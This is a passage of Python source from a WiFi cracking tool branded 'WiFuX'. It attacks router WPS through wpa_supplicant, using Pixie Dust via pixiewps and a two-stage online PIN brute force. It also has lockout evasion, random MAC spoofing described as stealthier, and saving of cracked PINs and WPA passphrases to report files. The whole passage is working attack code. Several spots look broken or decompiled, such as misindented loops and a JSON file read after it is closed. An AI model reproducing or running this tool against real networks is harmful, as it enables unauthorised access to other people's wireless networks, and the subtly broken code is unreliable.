        self.pixiewps_dir = f'{user_home}/.WiFuX/pixiewps/'
        self.reports_dir = os.path.dirname(os.path.abspath(sys.argv[0])) + '/reports/'
        if not os.path.exists(self.sessions_dir):
            os.makedirs(self.sessions_dir)
        if not os.path.exists(self.pixiewps_dir):
            os.makedirs(self.pixiewps_dir)
        self.generator = WPSpin()
        self.storage = StorageManager(self.sessions_dir)
        self.json_output = None
        self.csv_output = None
        self.log_file = None
        self.vuln_list_file = None
        self.add_to_vuln_list = False
        atexit.register(self.cleanup)

    def __init_wpa_supplicant(self):
        print(f'{info} Running wpa_supplicant…')
        cmd = 'wpa_supplicant -K -d -Dnl80211,wext,hostapd,wired -i{} -c{}'.format(self.interface, self.tempconf)
        self.wpas = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        while True:
            ret = self.wpas.poll()
            if ret is not None and ret != 0:
                output = ''
                if self.wpas.stdout:
                    output = self.wpas.stdout.read(2000)
                reason = f'{warn} wpa_supplicant failed (exit code {ret}).'
                if 'nl80211' in output and 'failed' in output.lower():
                    reason += f'\n{warn} Reason: nl80211 driver not supported — try a different interface or driver.'
                elif 'Operation not permitted' in output or 'SIOCSIFFLAGS' in output:
                    reason += f'\n{warn} Reason: Permission denied — run as root (sudo).'
                elif 'rfkill' in output.lower():
                    reason += f'\n{warn} Reason: Interface blocked by rfkill — run: rfkill unblock wifi'
                elif 'No such device' in output or 'invalid interface' in output.lower():
                    reason += f'\n{warn} Reason: Interface "{self.interface}" not found — check interface name.'
                elif 'Already exists' in output:
                    reason += f'\n{warn} Reason: Another wpa_supplicant instance is running — kill it first.'
                else:
                    reason += f'\n{warn} Reason: Unknown — check interface name and permissions.'
                raise ValueError(reason)
            if os.path.exists(self.wpas_ctrl_path):
                return
            time.sleep(0.1)

    @staticmethod
    def _explain_wpas_not_ok_status(command, respond):
        if command.startswith(('WPS_REG', 'WPS_PBC')) and respond == 'UNKNOWN COMMAND':
            return f'{warn} wpa_supplicant compiled without WPS support. Build with "CONFIG_WPS=y" or install a WPS-enabled version.'
        return f'{warn} Something went wrong — check debug log (-v flag for details)'

    def sendOnly(self, command):
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)

    def sendAndReceive(self, command):
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
        try:
            b, address = self.retsock.recvfrom(4096)
        except socket.timeout:
            print(f'{warn} Socket recv timed out — wpa_supplicant not responding')
            return ''
        inmsg = b.decode('utf-8', errors='replace')
        return inmsg

    def __handle_wpas(self, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        line = self.wpas.stdout.readline()
        if not line:
            self.wpas.wait()
            return False
        line = line.rstrip('\n')
        if verbose:
            sys.stderr.write(line + '\n')
        if line.startswith('WPS: '):
            if 'Building Message M' in line:
                n = int(line.split('Building Message M')[1].replace('D', ''))
                self.connection_status.last_m_message = n
                print(f'{info} Sending WPS Message M{n}…')
                return True
            if 'Received M' in line:
                n = int(line.split('Received M')[1])
                self.connection_status.last_m_message = n
                print(f'{info} Received WPS Message M{n}')
                if n == 5:
                    print(f'{ok} The first half of the PIN is valid')
                    self._m57_start_time = time.time()
                    return True
                if n == 7:
                    self._m57_start_time = None
                return True
            if 'Received WSC_NACK' in line:
                self.connection_status.status = 'WSC_NACK'
                record_nack(getattr(self, '_current_bssid', None))
                print(f'{info} Received WSC NACK')
                print(f'{err} Error: wrong PIN code')
                return True
            if 'Enrollee Nonce' in line and 'hexdump' in line:
                self.pixie_creds.e_nonce = get_hex(line)
                if len(self.pixie_creds.e_nonce) != 32:
                    print(f'{warn} Invalid E-Nonce length, skipping')
                    return True
                if pixiemode:
                    print(f'{p_ok} E-Nonce: {self.pixie_creds.e_nonce}')
                return True
            if 'DH own Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pkr = get_hex(line)
                if len(self.pixie_creds.pkr) != 384:
                    print(f'{warn} Invalid PKR length, skipping')
                    return True
                if pixiemode:
                    print(f'{p_ok} PKR: {self.pixie_creds.pkr}')
                return True
            if 'DH peer Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pke = get_hex(line)
                if len(self.pixie_creds.pke) != 384:
                    print(f'{warn} Invalid PKE length, skipping')
                    return True
                if pixiemode:
                    print(f'{p_ok} PKE: {self.pixie_creds.pke}')
                return True
            if 'AuthKey' in line and 'hexdump' in line:
                self.pixie_creds.authkey = get_hex(line)
                if len(self.pixie_creds.authkey) != 64:
                    print(f'{warn} Invalid AuthKey length, skipping')
                    return True
                if pixiemode:
                    print(f'{p_ok} AuthKey: {self.pixie_creds.authkey}')
                return True
            if 'E-Hash1' in line and 'hexdump' in line:
                self.pixie_creds.e_hash1 = get_hex(line)
                if len(self.pixie_creds.e_hash1) != 64:
                    print(f'{warn} Invalid E-Hash1 length, skipping')
                    return True
                if pixiemode:
                    print(f'{p_ok} E-Hash1: {self.pixie_creds.e_hash1}')
                return True
            if 'E-Hash2' in line and 'hexdump' in line:
                self.pixie_creds.e_hash2 = get_hex(line)
                if len(self.pixie_creds.e_hash2) != 64:
                    print(f'{warn} Invalid E-Hash2 length, skipping')
                    return True
                if pixiemode:
                    print(f'{p_ok} E-Hash2: {self.pixie_creds.e_hash2}')
                return True
            if 'Network Key' in line and 'hexdump' in line:
                self.connection_status.status = 'GOT_PSK'
                self.connection_status.wpa_psk = bytes.fromhex(get_hex(line)).decode('utf-8', errors='replace')
            return True
        if ': State: ' in line:
            if '-> SCANNING' in line:
                self.connection_status.status = 'scanning'
                print(f'{info} Scanning…')
            return True
        if 'WPS-FAIL' in line and self.connection_status.status != '':
            self.connection_status.status = 'WPS_FAIL'
            print(f'{err} wpa_supplicant returned WPS-FAIL')
            return True
        if 'Trying to authenticate with' in line:
            self.connection_status.status = 'authenticating'
            if 'SSID' in line:
                self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            print(f'{info} Authenticating…')
            return True
        if 'Authentication response' in line:
            print(f'{ok} Authenticated')
            return True
        if 'Trying to associate with' in line:
            self.connection_status.status = 'associating'
            if 'SSID' in line:
                self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            print(f'{info} Associating with AP…')
            return True
        if 'Associated with' in line and self.interface in line:
            bssid = line.split()[-1].upper()
            if self.connection_status.essid:
                print(f'{ok} Associated with {bssid} (ESSID: {self.connection_status.essid})')
                return True
            print(f'{ok} Associated with {bssid}')
            return True
        if 'EAPOL: txStart' in line:
            self.connection_status.status = 'eapol_start'
            print(f'{info} Sending EAPOL Start…')
            return True
        if 'EAP entering state IDENTITY' in line:
            print(f'{info} Received Identity Request')
            return True
        if 'using real identity' in line:
            print(f'{info} Sending Identity Response…')
            return True
        if pbc_mode and 'selected BSS ' in line:
            bssid = line.split('selected BSS ')[-1].split()[0].upper()
            self.connection_status.bssid = bssid
            print(f'{iinfo} Selected AP: {bssid}')
        return True

    def __runPixiewps(self, showcmd=False, full_range=False):
        print(f'{info} Running Pixiewps…')
        cmd = self.pixie_creds.get_pixie_cmd(full_range)
        if showcmd:
            print(cmd)
        r = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE, stderr=sys.stdout, encoding='utf-8', errors='replace')
        print(r.stdout)
        if r.returncode == 0:
            lines = r.stdout.splitlines()
            for line in lines:
                if '[+]' in line and 'WPS pin' in line:
                    import re
                    match = re.search("WPS pin[^:]*:\\s*([\\w\\'<>-]+)", line, re.IGNORECASE)
                    if not match:
                        continue
                pin = match.group(1).strip()
                if pin == '<empty>':
                    pin = "''"
                return pin

    def __credentialPrint(self, wps_pin=None, wpa_psk=None, essid=None):
        print(f'\n{cyan}┌─[ WiFuX ]─•─[ CRACKED ]────────────────────────────┐{reset}')
        print(f'{cyan}│{reset}')
        print(f'{cyan}│{reset}  {green}PIN  :{reset} {str(wps_pin)}')
        print(f'{cyan}│{reset}  {green}PSK  :{reset} {str(wpa_psk)}')
        print(f'{cyan}│{reset}  {green}SSID :{reset} {str(essid)}')
        print(f'{cyan}│{reset}')
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}\n')
        save_entry(ssid=essid, pin=wps_pin, psk=wpa_psk)

    def __saveResult(self, bssid, essid, wps_pin, wpa_psk):
        clear_lockout(bssid)
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)
        filename = self.reports_dir + 'stored'
        dateStr = datetime.now().strftime('%d/%m/%y %H:%M')
        csv_file = filename + '.csv'
        if os.path.exists(csv_file):
            with open(csv_file, 'r', newline='', encoding='utf-8') as f:
                rows = list(csv.reader(f, delimiter=';', quoting=csv.QUOTE_ALL))
            rows = [r for r in rows if not len(r) > 1 if r[1].upper() != bssid.upper()]
            with open(csv_file, 'w', newline='', encoding='utf-8') as f:
                csv.writer(f, delimiter=';', quoting=csv.QUOTE_ALL).writerows(rows)
        with open(filename + '.txt', 'a', encoding='utf-8') as file:
            file.write('{}\nBSSID: {}\nESSID: {}\nWPS PIN: {}\nWPA PSK: {}\n\n'.format(dateStr, bssid, essid, wps_pin, wpa_psk))
        writeTableHeader = not os.path.isfile(csv_file)
        with open(csv_file, 'a', newline='', encoding='utf-8') as file:
            csvWriter = csv.writer(file, delimiter=';', quoting=csv.QUOTE_ALL)
            if writeTableHeader:
                csvWriter.writerow(['Date', 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK'])
            csvWriter.writerow([dateStr, bssid, essid, wps_pin, wpa_psk])
        print(f'{iinfo} Credentials saved to {filename}.txt, {filename}.csv')
        self.storage.save_cracked(bssid, essid, wps_pin, wpa_psk)
        if self.add_to_vuln_list and self.vuln_list_file:
            self.storage.add_to_vuln_list(self.vuln_list_file, bssid, essid)
        try:
            rg = ReportGenerator(self.reports_dir)
            rg.save_json({'bssid': bssid, 'essid': essid, 'pin': wps_pin, 'psk': wpa_psk, 'date': datetime.now().strftime('%d/%m/%y %H:%M')}, filename='stored_latest.json')
        except Exception:
            pass
        if self.json_output:
            try:
                existing = []
                if os.path.exists(self.json_output):
                    with open(self.json_output, 'r', encoding='utf-8') as jf:
                        pass
                    try:
                        try:
                            existing = json.load(jf)
                            if not isinstance(existing, list):
                                existing = [existing]
                        except Exception:
                            existing = []
                    finally:
                        pass
            except Exception as e:
                print(f'{warn} --json-output write error: {e}')
            existing.append({'bssid': bssid, 'essid': essid, 'pin': wps_pin, 'psk': wpa_psk, 'date': datetime.now().strftime('%d/%m/%y %H:%M:%S')})
            with open(self.json_output, 'w', encoding='utf-8') as jf:
                json.dump(existing, jf, indent=2, ensure_ascii=False)
            try:
                print(f'{ok} JSON output → {self.json_output}')
            except Exception as e:
                print(f'{warn} --json-output write error: {e}')
        if self.csv_output:
            try:
                write_header = not os.path.exists(self.csv_output)
                with open(self.csv_output, 'a', newline='', encoding='utf-8') as cf:
                    writer = csv.writer(cf, delimiter=';', quoting=csv.QUOTE_ALL)
                    if write_header:
                        writer.writerow(['Date', 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK'])
                    writer.writerow([datetime.now().strftime('%d/%m/%y %H:%M'), bssid, essid, wps_pin, wpa_psk])
                print(f'{ok} CSV output → {self.csv_output}')
            except Exception as e:
                print(f'{warn} --csv-output write error: {e}')
        if self.log_file:
            try:
                with open(self.log_file, 'a', encoding='utf-8') as lf:
                    lf.write(f'[{datetime.now().strftime('%d/%m/%y %H:%M:%S')}] CRACKED | BSSID: {bssid} | ESSID: {essid} | PIN: {wps_pin} | PSK: {wpa_psk}\n')
            except Exception as e:
                print(f'{warn} --log-file write error: {e}')
                return

    def __savePin(self, bssid, pin):
        filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
        with open(filename, 'w') as file:
            file.write(pin)
        print(f'{iinfo} PIN saved in {filename}')

    def __prompt_wpspin(self, bssid):
        pins = self.generator.getSuggested(bssid)
        if len(pins) > 1:
            print(f'{iinfo} PINs generated for {bssid}:')
            print('{:<3} {:<10} {:<}'.format('#', 'PIN', 'Name'))
            for i, pin in enumerate(pins):
                number = '{})'.format(i + 1)
                line = '{:<3} {:<10} {:<}'.format(number, pin['pin'], pin['name'])
                print(line)
            pinNo = input('[\x1b[1;33m?\x1b[1;37m] Select the PIN: ')
            try:
                if int(pinNo) in range(1, len(pins) + 1):
                    pin = pins[int(pinNo) - 1]['pin']
                else:
                    raise IndexError
            except Exception:
                print(f'{warn} Invalid number')
            return pin
        if len(pins) == 1:
            pin = pins[0]
            print(f'{iinfo} The only probable PIN is selected:', pin['name'])
            pin = pin['pin']
            return pin

    def __wps_connection(self, bssid=None, pin=None, pixiemode=False, pbc_mode=False, verbose=None):
        self._current_bssid = bssid
        if not verbose:
            verbose = self.print_debug
        self.pixie_creds.clear()
        self.connection_status.clear()
        self._m57_start_time = None
        if self.wpas and self.wpas.stdout:
            self.wpas.stdout.read(300)
        if pbc_mode:
            if bssid:
                print(f'{info} Starting WPS push button connection to {bssid}…')
                cmd = f'WPS_PBC {bssid}'
            else:
                print(f'{info} Starting WPS push button connection…')
                cmd = 'WPS_PBC'
        else:
            print(f"{info} Trying PIN '{pin}'…")
            cmd = f'WPS_REG {bssid} {pin}'
        r = self.sendAndReceive(cmd)
        if 'OK' not in r:
            self.connection_status.status = 'WPS_FAIL'
            print(self._explain_wpas_not_ok_status(cmd, r))
            return False
        while True:
            res = self.__handle_wpas(pixiemode=pixiemode, pbc_mode=pbc_mode, verbose=verbose)
            if not res:
                pass
            elif self.connection_status.status == 'WSC_NACK':
                pass
            elif self.connection_status.status == 'GOT_PSK':
                pass
            elif self.connection_status.status == 'WPS_FAIL':
                pass
            else:
                if self._m57_start_time is None:
                    continue
                if time.time() - self._m57_start_time > self.m57_timeout:
                    break
                continue
                if not verbose:
                    break
                print(f'{warn} M5/M7 timeout ({self.m57_timeout}s) — treating as WPS_FAIL')
                self.connection_status.status = 'WPS_FAIL'
        self.sendOnly('WPS_CANCEL')
        if self.connection_status.status == 'GOT_PSK':
            return True
        return False

    def single_connection(self, bssid=None, pin=None, pixiemode=False, pbc_mode=False, showpixiecmd=False, pixieforce=False, store_pin_on_fail=False):
        if bssid and not pbc_mode and self.storage.is_cracked(bssid):
            info = self.storage.get_cracked_info(bssid)
            print(f'\n{warn} This network was already cracked!')
            print(f'{warn} Date   : {info.get('date', 'N/A')}')
            print(f'{warn} ESSID  : {info.get('essid', 'N/A')}')
            print(f'{warn} PIN    : {info.get('pin', 'N/A')}')
            print(f'{warn} PSK    : {info.get('psk', 'N/A')}')
            ans = input('[\x1b[1;33m?\x1b[1;37m] Password may have changed. Re-attack? [y/N] ')
            if ans.lower() != 'y':
                return False
            try:
                self.wpas.terminate()
                self.wpas.wait(timeout=5)
            except Exception:
                pass
            time.sleep(1)
            self.__init_wpa_supplicant()
        if bssid and not pbc_mode and self.print_debug:
            try:
                pentest = UnifiedRouterPentest(self.interface, vuln_list_file=self.vuln_list_file)
                essid_hint = getattr(self.connection_status, 'essid', '') or ''
                pentest.run(bssid, essid_hint, security_type='WPA2')
            except Exception:
                pass
        if bssid and not pbc_mode and getattr(self, 'check_vuln', False):
            try:
                essid_hint = getattr(self.connection_status, 'essid', '') or ''
                self.check_and_report_vuln(bssid, essid=essid_hint)
            except Exception:
                pass
        if not pin:
            if pixiemode:
                try:
                    filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                    with open(filename, 'r') as file:
                        t_pin = file.readline().strip()
                        if input('[\x1b[1;33m?\x1b[1;37m] Use previously calculated PIN {}? [n/Y] '.format(t_pin)).lower() != 'n':
                            pin = t_pin
                        else:
                            raise FileNotFoundError
                except FileNotFoundError:
                    pin = self.generator.getLikely(bssid) or '12345670'
            elif not pbc_mode:
                pin = self.__prompt_wpspin(bssid) or '12345670'
        if pbc_mode:
            self.__wps_connection(bssid, pbc_mode=pbc_mode)
            bssid = self.connection_status.bssid
            pin = '<PBC mode>'
        elif store_pin_on_fail:
            try:
                self.__wps_connection(bssid, pin, pixiemode)
            except (KeyboardInterrupt, EOFError):
                print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
                self.__savePin(bssid, pin)
                return False
        else:
            self.__wps_connection(bssid, pin, pixiemode)
        if self.connection_status.status == 'GOT_PSK':
            self.__credentialPrint(pin, self.connection_status.wpa_psk, self.connection_status.essid)
            self.__saveResult(bssid, self.connection_status.essid, pin, self.connection_status.wpa_psk)
            if not pbc_mode:
                filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                try:
                    os.remove(filename)
                except FileNotFoundError:
                    pass
                return True
            return True
        if pixiemode:
            if self.pixie_creds.got_all():
                pin = self.__runPixiewps(showpixiecmd, pixieforce)
                if pin:
                    return self.single_connection(bssid, pin, pixiemode=False, store_pin_on_fail=True)
                return False
            print(f'{warn} Not enough data to run Pixie Dust attack')
            return False
        if store_pin_on_fail:
            self.__savePin(bssid, pin)
        return False

    def __first_half_bruteforce(self, bssid, f_half, delay=None):
        checksum = self.generator.checksum
        while int(f_half) < 10000:
            if self.max_attempts > 0 and self.attack_stats['attempts'] >= self.max_attempts:
                print(f'{warn} Maximum attempts reached')
                return False
            t = int(f_half + '000')
            pin = '{}000{}'.format(f_half, checksum(t))
            self.attack_stats['attempts'] += 1
            self.attack_stats['last_pin'] = pin
            self.apply_delays()
            if self.mac_changer:
                self.change_mac_address()
            if delay and not self.delay:
                time.sleep(delay)
            if self.attack_stats['attempts'] % 10 == 0:
                self.display_attack_progress(pin)
            if self.attack_stats['attempts'] % 50 == 0:
                self._autosave_session(bssid, f_half + '000')
            self.single_connection(bssid, pin)
            if self.connection_status.isFirstHalfValid():
                print(f'{ok} First half found: {f_half}')
                self.attack_stats['consecutive_failures'] = 0
                self.attack_stats['consecutive_timeouts'] = 0
                return f_half
            if self.connection_status.status == 'WSC_NACK':
                self.handle_attack_failure('nack')
                f_half = str(int(f_half) + 1).zfill(4)
                self.bruteforce.registerAttempt(f_half)
            elif self.connection_status.status == 'WPS_FAIL':
                self.handle_attack_failure('timeout')
                print(f'{warn} WPS transaction failed, re-trying last pin')
            else:
                self.attack_stats['consecutive_failures'] = 0
                f_half = str(int(f_half) + 1).zfill(4)
                self.bruteforce.registerAttempt(f_half)
        print(f'{err} First half not found')
        return False

    def __second_half_bruteforce(self, bssid, f_half, s_half, delay=None):
        checksum = self.generator.checksum
        while int(s_half) < 1000:
            if self.max_attempts > 0 and self.attack_stats['attempts'] >= self.max_attempts:
                print(f'{warn} Maximum attempts reached')
                return False
            t = int(f_half + s_half)
            pin = '{}{}{}'.format(f_half, s_half, checksum(t))
            self.attack_stats['attempts'] += 1
            self.attack_stats['last_pin'] = pin
            self.apply_delays()
            if self.mac_changer:
                self.change_mac_address()
            if delay and not self.delay:
                time.sleep(delay)
            if self.attack_stats['attempts'] % 10 == 0:
                self.display_attack_progress(pin)
            if self.attack_stats['attempts'] % 50 == 0:
                self._autosave_session(bssid, f_half + s_half)
            self.single_connection(bssid, pin)
            if self.connection_status.last_m_message > 6:
                print(f'{ok} Complete PIN found: {pin}')
                self.attack_stats['consecutive_failures'] = 0
                return pin
            if self.connection_status.status == 'WSC_NACK':
                self.handle_attack_failure('nack')
                s_half = str(int(s_half) + 1).zfill(3)
                self.bruteforce.registerAttempt(f_half + s_half)
            elif self.connection_status.status == 'WPS_FAIL':
                self.handle_attack_failure('timeout')
                print(f'{warn} WPS transaction failed, re-trying last pin')
            else:
                self.attack_stats['consecutive_failures'] = 0
                s_half = str(int(s_half) + 1).zfill(3)
                self.bruteforce.registerAttempt(f_half + s_half)
        return False

    def _autosave_session(self, bssid, current_mask):
        try:
            session_data = {'bssid': bssid.upper(), 'interface': self.interface, 'timestamp': datetime.now().isoformat(), 'current_mask': current_mask, 'attempts': self.attack_stats['attempts'], 'last_pin': self.attack_stats.get('last_pin'), 'start_time': self.attack_stats.get('start_time'), 'statistics': {'consecutive_failures': self.attack_stats['consecutive_failures'], 'consecutive_timeouts': self.attack_stats['consecutive_timeouts'], 'consecutive_nacks': self.attack_stats['consecutive_nacks']}}
            fname = bssid.replace(':', '').upper() + '.session.json'
            fpath = os.path.join(self.sessions_dir, fname)
            with open(fpath, 'w', encoding='utf-8') as f:
                json.dump(session_data, f, indent=2, default=str)
            if self.print_debug:
                print(f'{iinfo} Auto-saved session → {fpath} (attempt #{self.attack_stats['attempts']})')
                return
        except Exception as e:
            print(f'{warn} Auto-save failed: {e}')
            return

    def smart_bruteforce(self, bssid, start_pin=None, delay=None):
        if not start_pin or len(start_pin) < 4:
            full_session_path = os.path.join(self.sessions_dir, bssid.replace(':', '').upper() + '.session.json')
            if os.path.exists(full_session_path):
                try:
                    with open(full_session_path, 'r', encoding='utf-8') as f:
                        sess = json.load(f)
                    saved_mask = sess.get('current_mask', '0000')
                    saved_attempts = sess.get('attempts', 0)
                    ans = input(f'[{yellow}?{reset}] Restore session for {bssid}? Mask: {saved_mask} | Attempts: {saved_attempts} [n/Y] ')
                    if ans.lower() != 'n':
                        mask = saved_mask
                        self.attack_stats['attempts'] = saved_attempts
                        stats = sess.get('statistics', {})
                        self.attack_stats['consecutive_failures'] = stats.get('consecutive_failures', 0)
                        self.attack_stats['consecutive_timeouts'] = stats.get('consecutive_timeouts', 0)
                        self.attack_stats['consecutive_nacks'] = stats.get('consecutive_nacks', 0)
                        print(f'{ok} Session restored — resuming from attempt #{saved_attempts}')
                    else:
                        mask = '0000'
                        os.remove(full_session_path)
                except Exception:
                    mask = '0000'
                else:
                    os.remove(full_session_path)
                    saved_mask = self.storage.load_bruteforce_session(bssid)
                    if saved_mask:
                        try:
                            ans = input('[\x1b[1;33m?\x1b[1;37m] Restore previous session for {}? Last PIN: {} [n/Y] '.format(bssid, saved_mask))
                            if ans.lower() != 'n':
                                mask = saved_mask
                            else:
                                mask = '0000'
                                self.storage.delete_bruteforce_session(bssid)
                        except Exception:
                            mask = '0000'
                    else:
                        try:
                            filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
                            with open(filename, 'r') as file:
                                legacy_mask = file.readline().strip()
                            ans = input('[\x1b[1;33m?\x1b[1;37m] Restore previous session for {}? [n/Y] '.format(bssid))
                            if ans.lower() != 'n':
                                mask = legacy_mask
                            else:
                                mask = '0000'
                        except FileNotFoundError:
                            mask = '0000'
                        mask = start_pin[:7]
        restored_attempts = self.attack_stats.get('attempts', 0)
        restored_failures = self.attack_stats.get('consecutive_failures', 0)
        restored_timeouts = self.attack_stats.get('consecutive_timeouts', 0)
        restored_nacks = self.attack_stats.get('consecutive_nacks', 0)
        self.attack_stats = {'attempts': restored_attempts, 'start_time': time.time(), 'consecutive_failures': restored_failures, 'consecutive_timeouts': restored_timeouts, 'consecutive_nacks': restored_nacks, 'last_pin': None, 'lock_detected': False}
        try:
            self.bruteforce = BruteforceStatus()
            self.bruteforce.mask = mask
            if len(mask) == 4:
                f_half = self.__first_half_bruteforce(bssid, mask, delay)
                if f_half and self.connection_status.status != 'GOT_PSK':
                    self.__second_half_bruteforce(bssid, f_half, '001', delay)
            elif len(mask) == 7:
                f_half = mask[:4]
                s_half = mask[4:]
                self.__second_half_bruteforce(bssid, f_half, s_half, delay)
            if self.connection_status.status != 'GOT_PSK':
                raise KeyboardInterrupt
            self.storage.delete_bruteforce_session(bssid)
            full_session_path = os.path.join(self.sessions_dir, bssid.replace(':', '').upper() + '.session.json')
        except (KeyboardInterrupt, EOFError):
            print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
            self._print_bruteforce_summary(bssid)
            self.storage.save_bruteforce_session(bssid, self.bruteforce.mask)
            filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
            with open(filename, 'w') as file:
                file.write(self.bruteforce.mask)
            if not None:
                pass
            print(f'{iinfo} Session saved in {self.sessions_dir}')
            if self.loop:
                raise KeyboardInterrupt
            return
        try:
            try:
                if os.path.exists(full_session_path):
                    os.remove(full_session_path)
                    return
            except Exception:
                return
        except (KeyboardInterrupt, EOFError):
            print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
            self._print_bruteforce_summary(bssid)
            self.storage.save_bruteforce_session(bssid, self.bruteforce.mask)
            filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
            with open(filename, 'w') as file:
                file.write(self.bruteforce.mask)
            if not None:
                pass
            print(f'{iinfo} Session saved in {self.sessions_dir}')
            if self.loop:
                raise KeyboardInterrupt
            return
        finally:
            if not None:
                pass

    def handle_attack_failure(self, failure_type='timeout'):
        '''Handle various attack failure scenarios with adaptive logic'''

        self.attack_stats['consecutive_failures'] += 1
        if failure_type == 'timeout':
            self.attack_stats['consecutive_timeouts'] += 1
            time.sleep(2)
            if self.attack_stats['consecutive_timeouts'] >= 5:
                print(f'{warn} Multiple consecutive timeouts — interface may be struggling')
                self.lock_delay = min(self.lock_delay + 5, 120)
                print(f'{info} Lock delay increased to {self.lock_delay}s')
                self.attack_stats['consecutive_timeouts'] = 0
        elif failure_type == 'nack':
            self.attack_stats['consecutive_nacks'] += 1
            if self.attack_stats['consecutive_nacks'] >= self.nack_threshold:
                print(f'{warn} Multiple NACKs received — wrong PIN range')
                self.attack_stats['consecutive_nacks'] = 0
        elif failure_type == 'lock':
            self.attack_stats['lock_detected'] = True
            if not self.ignore_locks:
                print(f'{warn} AP has locked WPS — waiting {self.lock_delay}s…')
                time.sleep(self.lock_delay)
                self.attack_stats['lock_detected'] = False
            else:
                print(f'{info} AP locked but ignore-locks enabled, continuing…')
        if self.fail_wait > 0 and self.attack_stats['consecutive_failures'] >= 10:
            print(f'{info} Sleeping {self.fail_wait}s after {self.attack_stats['consecutive_failures']} consecutive failures…')
            time.sleep(self.fail_wait)
            self.attack_stats['consecutive_failures'] = 0

    def apply_delays(self):
        '''Apply configured delay between attempts'''

        if self.delay > 0:
            time.sleep(self.delay)
        if self.recurring_delay:
            count, delay = self.recurring_delay
            if self.attack_stats['attempts'] > 0 and self.attack_stats['attempts'] % count == 0:
                print(f'{info} Recurring delay: sleeping {delay}s after {count} attempts…')
                time.sleep(delay)

    def display_attack_progress(self, current_pin=None):
        '''Display attack progress with statistics'''

        if not self.attack_stats['start_time']:
            return
        elapsed = time.time() - self.attack_stats['start_time']
        rate = self.attack_stats['attempts'] / elapsed if elapsed > 0 else 0
        print(f'{info} Progress: {self.attack_stats['attempts']} attempts | {rate:.2f} att/sec | {elapsed:.0f}s elapsed')
        if current_pin:
            print(f'{info} Current PIN: {current_pin}')

    def _print_bruteforce_summary(self, bssid):
        try:
            elapsed = 0
            rate = 0.0
            if self.attack_stats.get('start_time'):
                elapsed = time.time() - self.attack_stats['start_time']
                rate = self.attack_stats['attempts'] / elapsed if elapsed > 0 else 0.0
            mask = getattr(self.bruteforce, 'mask', 'N/A')
            last = self.attack_stats.get('last_pin') or 'N/A'
            h, rem = divmod(int(elapsed), 3600)
            m, s = divmod(rem, 60)
            elapsed_str = '{:02d}:{:02d}:{:02d}'.format(h, m, s)
            print(f'\n{cyan}┌─[ WiFuX ]─•─[ Bruteforce Summary ]─────────────────┐{reset}')
            print(f'{cyan}│{reset}  Target    : {yellow}{bssid}{reset}')
            print(f'{cyan}│{reset}  Attempts  : {green}{self.attack_stats['attempts']}{reset}')
            print(f'{cyan}│{reset}  Last PIN  : {white}{last}{reset}')
            print(f'{cyan}│{reset}  Mask      : {white}{mask}{reset}')
            print(f'{cyan}│{reset}  Elapsed   : {white}{elapsed_str}{reset}')
            print(f'{cyan}│{reset}  Rate      : {white}{rate:.2f} attempts/sec{reset}')
            if self.max_attempts > 0:
                remaining = max(0, self.max_attempts - self.attack_stats['attempts'])
                print(f'{cyan}│{reset}  Remaining : {white}{remaining} of {self.max_attempts}{reset}')
            print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}\n')
        except Exception:
            pass

    def change_mac_address(self):
        if not self.mac_changer:
            return
        new_mac = self._get_next_mac()
        if not new_mac:
            if self.print_debug:
                print(f'{warn} Could not determine current MAC — skipping change')
            return
        if self._mac_change_ip_link(new_mac):
            print(f'{info} MAC changed → {new_mac}')
            time.sleep(1)
            return
        if self._mac_change_macchanger(new_mac):
            print(f'{info} MAC changed → {new_mac} (via macchanger)')
            time.sleep(1)
            return
        if self.print_debug:
            print(f'{warn} MAC change failed — both ip link and macchanger methods unsuccessful')

    def _get_next_mac(self):
        '''Generate a fully random MAC address (vendor prefix kept local/private).
        Much stealthier than simply incrementing the last octet.'''

        import random as _rnd
        try:
            first = _rnd.randint(0, 254) & 254 | 2
            mac_parts = [f'{first:02x}', f'{_rnd.randint(0, 255):02x}', f'{_rnd.randint(0, 255):02x}', f'{_rnd.randint(0, 255):02x}', f'{_rnd.randint(0, 255):02x}', f'{_rnd.randint(0, 255):02x}']
            return ':'.join(mac_parts)
        except Exception:
            return

    def _mac_change_ip_link(self, new_mac):
        try:
            subprocess.run(['ip', 'link', 'set', self.interface, 'down'], check=False, capture_output=True, timeout=5)
            r = subprocess.run(['ip', 'link', 'set', self.interface, 'address', new_mac], capture_output=True, text=True, timeout=5)
            subprocess.run(['ip', 'link', 'set', self.interface, 'up'], check=False, capture_output=True, timeout=5)
            if r.returncode == 0:
                return True
        except Exception as e:
            if self.print_debug:
                print(f'{warn} ip link error: {e}')
            return False
        try:
            if self.print_debug:
                print(f'{warn} ip link MAC change failed: {r.stderr.strip()}')
            return False
        except Exception as e:
            if self.print_debug:
                print(f'{warn} ip link error: {e}')
            return False

